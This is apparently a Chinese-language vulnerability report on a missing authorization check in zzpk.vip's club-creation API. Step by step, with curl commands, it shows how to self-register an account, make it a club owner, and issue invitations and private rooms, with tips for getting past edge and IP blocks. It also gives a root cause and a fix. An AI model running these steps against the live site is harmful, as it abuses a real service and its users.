# zzpk.vip /v1/clubs 服务端授权缺失 → 任意自助注册账号成为俱乐部 owner

## 0. 一句话
`POST /v1/clubs` 对任意已登录（甚至零成本自注册的 practice）账号放行，不校验「是否具备俱乐部/代理授权」，
建完即 `role=owner` 并返回 7 项 boss caps；这些 caps 在 /my-role、/invitations、/rooms 上真实生效。
客户端（SPA）完全没有这个调用点，`/v1/me` 也一直说 `club.enabled=false` —— 约束只存在于前端。

## 1. 前置
```bash
BASE=https://zzpk.vip
UA='Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36'
# 每个请求都必须带下面三个头，否则 CF 边缘返回 1 字节 404
H=(-H "User-Agent: $UA" -H "Origin: https://zzpk.vip" -H "Referer: https://zzpk.vip/" -H "Content-Type: application/json")
# 出口：部分机房/香港段被源站 nginx 403，需换可用出口或走平台代理
```

## 2. 零成本开户（无需邀请码/手机/邮箱）
```bash
RID=$(openssl rand -hex 16); FP=$(openssl rand -hex 16)

# 2.1 领准入票，注意 pow_bits 通常为 0（无算力门槛）
curl -s "${H[@]}" -X POST "$BASE/v1/register/admission" \
  -d "{\"request_id\":\"$RID\",\"device_fingerprint\":\"$FP\"}"
# 201 {"expires_at":"...","pow_bits":0,"ticket":"<ticket>"}

# 2.2 自助注册，拿到 practice Bearer
curl -s "${H[@]}" -X POST "$BASE/v1/register" \
  -d "{\"username\":\"玩家<6位随机>\",\"password\":\"$(openssl rand -hex 16)\",\"device_fingerprint\":\"$FP\",\"screen\":\"412x915x2\",\"request_id\":\"$RID\",\"admission\":\"<ticket>\"}"
# 201 {"adapter":"practice","roles":["player"],"subject_id":"...","token":"<REDACTED>"}
TOKEN=<token>
```

## 3. 基线：确认这个账号本来没有任何俱乐部身份
```bash
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/me"
# 200 {"agent":{"enabled":false},"club":{"enabled":false},"managed_clubs":[],"player_no":15092}
```

## 4. 核心请求：自助建俱乐部
```bash
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" -X POST "$BASE/v1/clubs" \
  -d "{\"name\":\"pwn-club-<rand>\",\"request_id\":\"$(openssl rand -hex 16)\"}"
# 201 {"club_id":"<club_id>","owner_subject":"...","status":"active","allow_member_create":false,"version":1}
CLUB=<club_id>

# 读回角色与权限
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/clubs/$CLUB/my-role"
# 200 {"caps":["reports","members","agents_open","agents_rate","private_rooms","room_approval","bot_msg"],
#      "me":{"role":"owner","status":"active","perms":[同 7 项]}}
```

## 5. 证明 caps 不是空壳
```bash
# 5.1 签发一次性邀请（可反复签）
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" -X POST "$BASE/v1/clubs/$CLUB/invitations" \
  -d "{\"request_id\":\"$(openssl rand -hex 16)\"}"
# 201

# 5.2 创建私局，直接拿到 room_id + owner_token
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" -X POST "$BASE/v1/clubs/$CLUB/rooms" \
  -d '{"seats":6,"small_blind":10,"big_blind":20,"starting_stack":2000,"action_timeout_ms":20000,"request_id":"'"$(openssl rand -hex 16)"'"}'
# 201 {"room_id":"...","owner_token":"<REDACTED>","invitation":"<REDACTED>",...}

# 5.3 客户端状态仍然矛盾：/v1/me/private-club 为空
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" "$BASE/v1/me/private-club"
# 200 {}
```

## 6. 阴性对照（必须做，用来界定影响面）
```bash
# 拿同一 token 去打别人的真实俱乐部
curl -s "${H[@]}" -H "Authorization: Bearer $TOKEN" -X POST "$BASE/v1/clubs/<other_club_id>/rename" \
  -d '{"name":"pwn","request_id":"'"$(openssl rand -hex 16)"'"}'
# 403 {"error":"forbidden","message":"权限不足"}   ← 租户隔离有效

# 同样 403：POST /v1/clubs/<other>/botmsg/photo-parts、GET /v1/agent-payouts
```
结论：**纵向提权到「自建俱乐部 owner」成立；横向越权（读写他人俱乐部）不成立。**

## 7. 判据速查
| 观察点 | 正常预期 | 本目标实测 |
|---|---|---|
| GET /v1/me | club.enabled=false, managed_clubs=[] | 同（基线干净） |
| POST /v1/clubs | 403/需要授权 | **201 + club_id + owner_subject** |
| GET /v1/clubs/{id}/my-role | 403 或 role=member | **role=owner + 7 项 caps** |
| POST /v1/clubs/{id}/rooms | 需审批/需私房权限 | **201 room_id + owner_token** |
| GET /v1/me/private-club | 应有该俱乐部 | **200 {}（服务端状态未同步）** |
| POST 他人俱乐部 /rename | 403 | 403（隔离正常） |

## 8. 为什么是漏洞（根因）
- SPA 里没有 `POST /v1/clubs` 的调用点（grep bundle 无引用），说明该接口是未上线/内部使用的遗留入口，但生产网关暴露且**未挂任何授权中间件**。
- 业务上「成为俱乐部 boss / 开私局 / 发邀请」应当绑定白名单或人工开通（`/v1/me` 的 club.enabled 就是给前端做这个展示的），服务端却只校验了「已登录」，把准入判断完全交给了客户端。
- 结果是任意人可零成本批量开 club，占用管理面资源（发邀请、开私局、bot_msg），并可能用于拉真实玩家进入自有私局。

## 9. 修复建议（给报告用）
在 `/v1/clubs`（以及 `/invitations`、`/rooms`、`/my-role` 的管理动作）上补服务端授权：
校验账号的 club 开通状态/代理白名单 + 单账号 club 数量与频率限制；`/v1/me/private-club` 与 club 状态应以服务端状态机为唯一真源。

## 10. 原始证据
`/opt/artex/data/tasks/22/i30159/`：phase_write.json（建 club + my-role）、phase2_*.json、phase4.json（invitations/rooms）、phase5.json（跨俱乐部 403 对照）。